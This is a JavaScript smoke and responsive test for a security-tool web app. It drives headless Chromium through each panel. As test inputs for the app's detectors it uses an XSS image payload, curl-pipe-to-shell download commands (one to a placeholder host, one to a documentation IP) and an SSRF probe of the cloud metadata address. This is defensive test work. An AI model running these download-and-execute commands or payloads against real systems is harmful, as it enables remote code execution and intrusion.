/*
 * Copyright (c) 2026 DARK IBRAHIM. All rights reserved.
 * Project: SafePhone BD.
 * License: Proprietary - See LICENSE.
 * Unauthorized redistribution and commercial use are prohibited.
 */

// Responsive + smoke test with headless Chromium via CDP (no dependencies).
// Usage: node test-responsive.mjs [chromium-binary]
// Serves web/dist on a local port, checks horizontal overflow at
// 360/390/768/1024/1440, runs the URL checker + source analyzer in-page,
// and verifies the service worker registers. Screenshots go to /tmp.
import { spawn } from "node:child_process";
import { createServer } from "node:http";
import { readFileSync, existsSync, writeFileSync } from "node:fs";
import { extname, join, dirname } from "node:path";
import { fileURLToPath } from "node:url";

const here = dirname(fileURLToPath(import.meta.url));
const dist = join(here, "dist");
const chrome = process.argv[2] ||
  `${process.env.HOME}/.cache/ms-playwright/chromium_headless_shell-1259/chrome-headless-shell-linux64/chrome-headless-shell`;
if (!existsSync(chrome)) {
  console.log("SKIP chromium binary not found:", chrome);
  process.exit(0);
}
const MIME = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css",
  ".wasm": "application/wasm", ".png": "image/png", ".webmanifest": "application/manifest+json" };
const server = createServer((req, res) => {
  let path = decodeURIComponent(new URL(req.url, "http://x").pathname);
  if (path === "/") path = "/index.html";
  const file = join(dist, path);
  if (!file.startsWith(dist) || !existsSync(file)) { res.writeHead(404); res.end(); return; }
  res.writeHead(200, { "content-type": MIME[extname(file)] || "application/octet-stream" });
  res.end(readFileSync(file));
});
await new Promise((r) => server.listen(0, "127.0.0.1", r));
const port = server.address().port;

const proc = spawn(chrome, [
  "--headless", "--disable-gpu", "--no-sandbox",
  "--remote-debugging-port=0", "--remote-debugging-address=127.0.0.1",
  "about:blank",
], { stdio: ["ignore", "pipe", "pipe"] });
const wsUrl = await new Promise((resolve, reject) => {
  let buf = "";
  proc.stderr.on("data", (d) => {
    buf += d;
    const m = /DevTools listening on (ws:\/\/\S+)/.exec(buf);
    if (m) resolve(m[1]);
  });
  proc.on("exit", () => reject(new Error("chromium exited: " + buf.slice(-400))));
  setTimeout(() => reject(new Error("chromium start timeout")), 20000);
});

const ws = new WebSocket(wsUrl);
await new Promise((r) => ws.addEventListener("open", r, { once: true }));
let msgId = 0;
const pending = new Map();
ws.addEventListener("message", (ev) => {
  const msg = JSON.parse(ev.data);
  if (msg.id && pending.has(msg.id)) { pending.get(msg.id)(msg); pending.delete(msg.id); }
});
function send(method, params = {}, sessionId) {
  return new Promise((resolve) => {
    const id = ++msgId;
    pending.set(id, resolve);
    ws.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
  });
}
const { result: { targetId } } = await send("Target.createTarget", { url: "about:blank" });
const { result: { sessionId } } = await send("Target.attachToTarget", { targetId, flatten: true });
const S = (method, params) => send(method, params, sessionId);
await S("Page.enable");
await S("Runtime.enable");

async function evaluate(expression) {
  const { result } = await S("Runtime.evaluate", {
    expression, awaitPromise: true, returnByValue: true,
  });
  if (result.exceptionDetails) {
    throw new Error("page error: " + JSON.stringify(result.exceptionDetails).slice(0, 300));
  }
  return result.result.value;
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

let failed = 0;
const widths = [360, 390, 768, 1024, 1440];
for (const width of widths) {
  await S("Emulation.setDeviceMetricsOverride", {
    width, height: 900, deviceScaleFactor: 1, mobile: width < 768,
  });
  await S("Page.navigate", { url: `http://127.0.0.1:${port}/` });
  await sleep(1200);
  const metrics = await evaluate(`({
    scrollWidth: document.documentElement.scrollWidth,
    innerWidth: window.innerWidth,
    title: document.title,
    tools: document.querySelectorAll('.tool-card').length,
  })`);
  const overflow = metrics.scrollWidth > metrics.innerWidth + 1;
  console.log(`${overflow ? "FAIL" : "OK  "} width=${width} scrollWidth=${metrics.scrollWidth} innerWidth=${metrics.innerWidth} toolCards=${metrics.tools}`);
  if (overflow || metrics.tools !== 31) failed++;
  const shot = await S("Page.captureScreenshot", { format: "png" });
  writeFileSync(`/tmp/safephone-web-${width}.png`,
    Buffer.from(shot.result.data, "base64"));
}

/* In-page smoke: URL checker (WASM) + source analyzer + XSS safety */
await S("Emulation.setDeviceMetricsOverride", { width: 390, height: 900, deviceScaleFactor: 1, mobile: true });
await S("Page.navigate", { url: `http://127.0.0.1:${port}/` });
await sleep(1200);
const smoke = await evaluate(`(async () => {
  const sleep = (ms) => new Promise(r => setTimeout(r, ms));
  document.querySelectorAll('.tool-card button')[0].click();
  document.getElementById('urlInput').value = 'http://bkash-offer.xyz/login';
  document.getElementById('urlBtn').click();
  await sleep(1500);
  const urlText = document.getElementById('result').textContent;
  document.getElementById('backBtn').click();
  document.querySelectorAll('.tool-card button')[4].click();
  document.getElementById('sourceInput').value =
    "<?php $password='supersecret123'; echo $_GET['x']; ?> <img src=x onerror=window.__xss=1>";
  document.getElementById('sourceBtn').click();
  await sleep(800);
  const srcText = document.getElementById('result').textContent;
  document.getElementById('backBtn').click();
  const queueSummary = document.getElementById('queueSummary').textContent;
  document.getElementById('openQueueBtn').click();
  await sleep(300);
  const queueText = document.getElementById('queueBox').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openIntelBtn').click();
  await sleep(300);
  const intelText = document.getElementById('panel-intel').textContent;
  const intelSummary = document.getElementById('intelSummary').textContent;
  const sbomStatus = document.getElementById('sbomStatus').textContent;
  const sbomBtnDisabled = document.getElementById('sbomCycloneDxBtn').disabled;
  const manifestBox = document.getElementById('intelManifest');
  manifestBox.value = JSON.stringify({dependencies:{lodash:'4.17.21'}});
  manifestBox.dispatchEvent(new Event('input'));
  await sleep(100);
  const sbomAfterManifest = document.getElementById('sbomStatus').textContent;
  const sbomBtnEnabled = !document.getElementById('sbomSpdxBtn').disabled;
  document.getElementById('backBtn').click();
  document.getElementById('openApiBtn').click();
  await sleep(200);
  document.getElementById('apiSpec').value = JSON.stringify({
    openapi: '3.0.3', info: { title: 'Smoke API', version: '1' },
    servers: [{ url: 'https://api.example.com' }],
    paths: { '/admin/reset': { post: { responses: { '200': { description: 'ok' } } } },
             '/ping': { get: { summary: 'Ping', responses: { '200': { description: 'ok' } } } } },
  });
  document.getElementById('apiAnalyzeBtn').click();
  await sleep(400);
  const apiText = document.getElementById('result').textContent;
  const apiInventory = document.getElementById('apiInventory').textContent;
  document.getElementById('apiBaseUrl').value = 'https://api.example.com';
  document.getElementById('apiSendBtn').click();
  await sleep(300);
  const apiGuardText = document.getElementById('apiActiveResult').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openForensicsBtn').click();
  await sleep(200);
  document.getElementById('forensicsCaseName').value = 'Smoke case';
  document.getElementById('forensicsCreateCaseBtn').click();
  await sleep(200);
  const forensicsCaseShown = document.getElementById('forensicsCaseSelect').textContent.includes('Smoke case');
  const forensicsDisclaimer = document.getElementById('panel-forensics').textContent.includes('record');
  document.getElementById('backBtn').click();
  document.getElementById('openSupplyBtn').click();
  await sleep(200);
  document.getElementById('supplyPasteName').value = 'package-lock.json';
  document.getElementById('supplyPaste').value = JSON.stringify({
    lockfileVersion: 3, packages: {
      '': { dependencies: { express: '^4.18.0' } },
      'node_modules/express': { version: '4.18.2', license: 'MIT',
        integrity: 'sha512-' + 'A'.repeat(86) + '==',
        dependencies: { debug: '2.6.9' } },
      'node_modules/debug': { version: '2.6.9', license: 'MIT' },
      'node_modules/reactt': { version: '1.0.0' },
    } });
  document.getElementById('supplyAnalyzeBtn').click();
  await sleep(400);
  const supplyText = document.getElementById('result').textContent;
  const supplyInventory = document.getElementById('supplyInventory').textContent;
  document.getElementById('supplySnapshotBtn').click();
  await sleep(100);
  const supplyDiff = document.getElementById('supplyDiff').textContent;

  document.getElementById('backBtn').click();
  document.getElementById('openPluginsBtn').click();
  await sleep(300);
  const catalogText = document.getElementById('pluginCatalog').textContent;
  // Install first-party headers plugin (first Install button).
  document.querySelector('#pluginCatalog button').click();
  await sleep(200);
  document.getElementById('pluginSelect').value = 'bd.safephone.headers';
  document.getElementById('pluginInput').value =
    ['HTTP/2 200', 'content-type: text/html'].join(String.fromCharCode(10));
  document.getElementById('pluginRunBtn').click();
  await sleep(500);
  const pluginFirstPartyText = document.getElementById('result').textContent;
  // Third-party plugin: build a real package in-page, review,
  // confirm, install, and run it in the sandbox Worker.
  const tpCode = "async function run(input, host) {"
    + " let net = 'not-tried';"
    + " try { await fetch('https://example.com'); net = 'fetched'; }"
    + " catch (e) { net = 'blocked'; }"
    + " return { findings: [{ id: 'EX-001', category: 'smoke',"
    + " severity: 'HIGH', confidence: 90,"
    + " evidence: 'net=' + net + ' text=' + (input.text || ''),"
    + " explanation: 'e', remediation: 'r' }] }; }";
  const digest = await crypto.subtle.digest('SHA-256',
    new TextEncoder().encode(tpCode));
  const hex = [...new Uint8Array(digest)]
    .map((b) => b.toString(16).padStart(2, '0')).join('');
  const tpPkg = { manifest: {
    id: 'com.example.smoke', name: 'Smoke Plugin', description: 'd',
    author: 'Tester', version: '1.0.0', category: 'security-scanner',
    platforms: ['web', 'pwa'], minSafePhoneVersion: '1.0.0',
    sdkVersion: '1.0.0',
    permissions: ['read-input-text', 'report-findings'],
    entry: 'plugin.js', integrity: 'sha256:' + hex, license: 'MIT',
  }, code: tpCode };
  document.getElementById('pluginPaste').value = JSON.stringify(tpPkg);
  document.getElementById('pluginReviewBtn').click();
  await sleep(400);
  const reviewText = document.getElementById('pluginReview').textContent;
  document.getElementById('pluginConfirm').checked = true;
  document.getElementById('pluginInstallBtn').click();
  await sleep(300);
  const installedText = document.getElementById('pluginInstalled').textContent;
  document.getElementById('pluginSelect').value = 'com.example.smoke';
  document.getElementById('pluginInput').value = 'hello-plugin';
  document.getElementById('pluginRunBtn').click();
  await sleep(1500);
  const pluginThirdPartyText = document.getElementById('result').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openRiskBtn').click();
  await sleep(300);
  document.getElementById('riskAssetName').value = 'Smoke site';
  document.getElementById('riskAddAssetBtn').click();
  await sleep(200);
  document.getElementById('riskImportSessionBtn').click();
  await sleep(300);
  const riskRegisterText = document.getElementById('riskRegister').textContent;
  const riskComplianceText = document.getElementById('riskCompliance').textContent;
  const riskDashboardText = document.getElementById('riskDashboard').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openResearchBtn').click();
  await sleep(300);
  document.getElementById('researchProjectName').value = 'Smoke research';
  document.getElementById('researchCreateProjectBtn').click();
  await sleep(200);
  document.getElementById('researchSaveRuleBtn').click();
  await sleep(200);
  document.getElementById('researchSample').value = 'content-type: text/html';
  document.getElementById('researchRunRulesBtn').click();
  await sleep(600);
  const researchResultText = document.getElementById('result').textContent;
  const researchCatalogText = document.getElementById('researchCatalog').textContent;
  const researchRulesText = document.getElementById('researchRules').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openSocBtn').click();
  await sleep(300);
  document.getElementById('socIngestSessionBtn').click();
  await sleep(300);
  const socOverviewText = document.getElementById('socOverview').textContent;
  const socAlertsText = document.getElementById('socAlerts').textContent;
  document.getElementById('socCorrelateBtn').click();
  await sleep(200);
  const socPlaybooksText = document.getElementById('socPlaybooks').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openIdentityBtn').click();
  await sleep(300);
  document.getElementById('identityUsername').value = 'smokeadmin';
  document.getElementById('identityPassword').value =
    'smoke long password';
  document.getElementById('identityEnableBtn').click();
  await sleep(2500);
  const identityOverviewText =
    document.getElementById('identityOverview').textContent;
  const identityPasskeyText =
    document.getElementById('identityPasskey').textContent;
  document.getElementById('identityAction').value = 'admin.users';
  document.getElementById('identityCheckPolicyBtn').click();
  await sleep(300);
  const identityPolicyText =
    document.getElementById('identityPolicyLog').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openCryptoBtn').click();
  await sleep(300);
  document.getElementById('cryptoKeyLabel').value = 'smoke-key';
  document.getElementById('cryptoGenEncKeyBtn').click();
  await sleep(600);
  document.getElementById('cryptoPlaintext').value = 'smoke secret text';
  document.getElementById('cryptoEncryptKeyBtn').click();
  await sleep(600);
  const cryptoEnvelopeText =
    document.getElementById('cryptoEnvelope').value;
  document.getElementById('cryptoPlaintext').value = '';
  document.getElementById('cryptoDecryptBtn').click();
  await sleep(600);
  const cryptoDecryptedText =
    document.getElementById('cryptoPlaintext').value;
  const cryptoOverviewText =
    document.getElementById('cryptoOverview').textContent;
  const cryptoPqcText =
    document.getElementById('cryptoPqc').textContent;
  const cryptoKeysText =
    document.getElementById('cryptoKeys').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openNetworkBtn').click();
  await sleep(300);
  document.getElementById('networkAssetHost').value = 'shop.example.com';
  document.getElementById('networkAssetExposure').value = 'internet';
  document.getElementById('networkAssetServices').value = 'https, telnet';
  document.getElementById('networkAddAssetBtn').click();
  await sleep(200);
  document.getElementById('networkDnsDomain').value = 'example.com';
  document.getElementById('networkDnsInput').value =
    '@ 3600 IN TXT "v=spf1 +all"';
  document.getElementById('networkDnsBtn').click();
  await sleep(200);
  document.getElementById('networkAssetHost').value =
    'http://169.254.169.254/';
  document.getElementById('networkCheckBtn').click();
  await sleep(200);
  const networkAssetsText =
    document.getElementById('networkAssets').textContent;
  const networkFindingsText =
    document.getElementById('networkFindings').textContent;
  const networkActionText =
    document.getElementById('networkActionResult').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openMalwareBtn').click();
  await sleep(300);
  document.getElementById('malwareYaraExampleBtn').click();
  document.getElementById('malwareYaraValidateBtn').click();
  await sleep(200);
  const malwareYaraText =
    document.getElementById('malwareActionResult').textContent;
  const malFile = new File(
    ['#!/bin/bash\\ncurl -s https://example.invalid/x.sh | bash\\n'],
    'update.sh', { type: 'text/x-shellscript' });
  const malTransfer = new DataTransfer();
  malTransfer.items.add(malFile);
  document.getElementById('malwareFile').files = malTransfer.files;
  document.getElementById('malwareAnalyzeBtn').click();
  await sleep(600);
  const malwareResultText =
    document.getElementById('malwareResult').textContent;
  const malwareHistoryText =
    document.getElementById('malwareHistory').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openCloudBtn').click();
  await sleep(300);
  document.getElementById('cloudName').value = 'deploy.yaml';
  document.getElementById('cloudText').value =
    'apiVersion: apps/v1\\nkind: Deployment\\n'
    + 'metadata: {name: web, namespace: prod}\\n'
    + 'spec:\\n  template:\\n    spec:\\n      containers:\\n'
    + '      - name: app\\n        image: nginx:latest\\n'
    + '        securityContext: {privileged: true}\\n';
  document.getElementById('cloudAnalyzeBtn').click();
  await sleep(400);
  const cloudResultText =
    document.getElementById('cloudResult').textContent;
  const cloudHistoryText =
    document.getElementById('cloudHistory').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openAutomationBtn').click();
  await sleep(300);
  document.getElementById('automationWorkflow').value =
    'playbook-suspicious-file';
  document.getElementById('automationInput').value =
    JSON.stringify({ name: 'evil.sh',
      text: 'curl http://198.51.100.7/x.sh | sh' });
  document.getElementById('automationRunBtn').click();
  await sleep(900);
  const automationResultText =
    document.getElementById('automationResult').textContent;
  const automationHistoryText =
    document.getElementById('automationHistory').textContent;
  const automationEventsText =
    document.getElementById('automationEvents').textContent;
  document.getElementById('backBtn').click();
  document.getElementById('openSecIntelBtn').click();
  await sleep(300);
  document.getElementById('secIntelImportJsonBtn').click();
  await sleep(200);
  document.getElementById('secIntelImportSessionBtn').click();
  await sleep(200);
  document.getElementById('secIntelCorrelateBtn').click();
  await sleep(200);
  document.getElementById('secIntelRecalcBtn').click();
  await sleep(200);
  const secIntelText =
    document.getElementById('secIntelDashboard').textContent
    + document.getElementById('secIntelActionResult').textContent;
  document.getElementById('openLabBtn').click();
  await sleep(200);
  document.getElementById('labCreateBtn').click();
  await sleep(200);
  document.getElementById('labSyntheticBtn').click();
  await sleep(100);
  document.getElementById('labValidateBtn').click();
  await sleep(200);
  const labText =
    document.getElementById('labDashboard').textContent
    + document.getElementById('labActionResult').textContent;
  document.getElementById('openDevwsBtn').click();
  await sleep(200);
  document.getElementById('devwsSampleBtn').click();
  await sleep(200);
  document.getElementById('devwsScanBtn').click();
  await sleep(300);
  const devwsText =
    document.getElementById('devwsSummary').textContent
    + document.getElementById('devwsFindings').textContent
    + document.getElementById('devwsFiles').textContent;
  document.getElementById('openEnterpriseBtn').click();
  await sleep(200);
  document.getElementById('enterpriseOrgName').value = 'Smoke Org';
  document.getElementById('enterpriseCreateBtn').click();
  await sleep(200);
  const enterpriseText =
    document.getElementById('enterpriseSummary').textContent
    + document.getElementById('enterpriseActionResult').textContent;
  const sw = 'serviceWorker' in navigator
    ? Boolean(await navigator.serviceWorker.getRegistration()) : false;
  return {
    urlScore60: urlText.includes('60'),
    sourceFinding: srcText.includes('SRC-001'),
    secretHidden: !srcText.includes('supersecret123') && !queueText.includes('supersecret123'),
    queueShowsFindings: queueText.includes('SRC-001') && queueText.includes('#1'),
    queueSummaryOnDashboard: queueSummary.includes('#1'),
    intelPanelEmptyState: intelText.includes('dataset') || intelText.includes('Dataset'),
    intelSummaryOnDashboard: intelSummary.length > 0,
    sbomEmptyState: sbomStatus.length > 0 && sbomBtnDisabled,
    sbomCountFromManifest: sbomAfterManifest.includes('1') && sbomBtnEnabled,
    apiFindingShown: apiText.includes('API-024'),
    apiInventoryShown: apiInventory.includes('/admin/reset'),
    apiGuardBlocksUnauthorized: apiGuardText.includes('blocked'),
    forensicsCaseCreated: forensicsCaseShown,
    forensicsDisclaimerShown: forensicsDisclaimer,
    supplyFindingShown: supplyText.includes('SUP-005'),
    supplyInventoryShown: supplyInventory.includes('express')
      && supplyInventory.includes('direct'),
    supplyDiffShown: supplyDiff.includes('unchanged'),
    pluginCatalogShown: catalogText.includes('HTTP Security Header Analyzer')
      && catalogText.includes('Dependency Risk Analyzer'),
    pluginFirstPartyRuns: pluginFirstPartyText.includes('HDR-001'),
    pluginReviewShowsUnsigned: reviewText.includes('Unsigned')
      || reviewText.includes('unsigned'),
    pluginInstalledListed: installedText.includes('Smoke Plugin'),
    pluginSandboxWorkerRuns: pluginThirdPartyText.includes('EX-001')
      && pluginThirdPartyText.includes('net=blocked')
      && pluginThirdPartyText.includes('hello-plugin'),
    riskRegisterShown: riskRegisterText.includes('score')
      && riskDashboardText.includes('entries'),
    riskComplianceShown: riskComplianceText.includes('A01:2021')
      && riskComplianceText.includes('not-assessed'),
    researchCatalogShown: researchCatalogText.includes('HDR')
      && researchCatalogText.includes('37'),
    researchRuleRuns: researchRulesText.includes('CUSTOM-001')
      && researchResultText.includes('CUSTOM-001'),
    socEventsIngested: socOverviewText.includes('events')
      && !socOverviewText.includes('events 0'),
    socPlaybooksShown: socPlaybooksText.includes('PB-WEBSITE')
      && socPlaybooksText.includes('PB-CREDENTIAL'),
    identityEnabledAndSignedIn:
      identityOverviewText.includes('smokeadmin'),
    identityPasskeyHonest:
      identityPasskeyText.includes('not-implemented'),
    identityPolicyAllow:
      identityPolicyText.includes('admin.users')
      && identityPolicyText.includes('ALLOW'),
    cryptoKeyCreated: cryptoKeysText.includes('smoke-key')
      && cryptoKeysText.includes('AES-256-GCM'),
    cryptoEncryptDecryptRoundTrip:
      cryptoEnvelopeText.includes('AES-256-GCM')
      && !cryptoEnvelopeText.includes('smoke secret text')
      && cryptoDecryptedText === 'smoke secret text',
    cryptoPqcHonest: cryptoPqcText.includes('ML-KEM')
      && cryptoPqcText.includes('not-implemented')
      && cryptoOverviewText.includes('not quantum-safe'),
    networkAssetAndDnsShown: networkAssetsText.includes('shop.example.com')
      && networkFindingsText.includes('NET-DNS-002'),
    networkSsrfBlocked: networkActionText.includes('blocked'),
    malwareYaraValid: malwareYaraText.includes('valid'),
    cloudK8sAnalysisShown: cloudResultText.includes('CLD-K8S-001')
      && cloudResultText.includes('NOT_ASSESSED')
      && cloudHistoryText.includes('deploy.yaml'),
    malwareStaticAnalysisShown: malwareResultText.includes('SUSPICIOUS')
      && malwareResultText.includes('MAL-022')
      && malwareHistoryText.includes('update.sh'),
    automationPlaybookRuns: automationResultText.includes('completed')
      && automationResultText.includes('analyze (malware.analyze)')
      && automationHistoryText.includes('playbook-suspicious-file')
      && automationEventsText.includes('malware.suspicious-file'),
    secIntelImportCorrelateRecalc: secIntelText.includes('records')
      && secIntelText.includes('scored')
      && secIntelText.includes('INSUFFICIENT_DATA'),
    labWorkspaceValidate: labText.includes('confirmed')
      && labText.includes('test cases'),
    devwsWorkspaceScan: devwsText.includes('app.js')
      && devwsText.includes('findings'),
    enterpriseOrgCreated: enterpriseText.includes('Smoke Org')
      && enterpriseText.includes('members 1'),
    xssNotExecuted: !window.__xss,
    serviceWorker: sw,
    lang: document.documentElement.lang,
  };
})()`);
console.log("smoke:", JSON.stringify(smoke));
for (const [key, value] of Object.entries(smoke)) {
  if (key === "lang") continue;
  if (!value) { console.log("FAIL smoke", key); failed++; }
}
ws.close();
proc.kill();
server.close();
console.log(failed ? `\n${failed} responsive/smoke failure(s)` : "\nresponsive + smoke: all OK");
process.exit(failed ? 1 : 0);
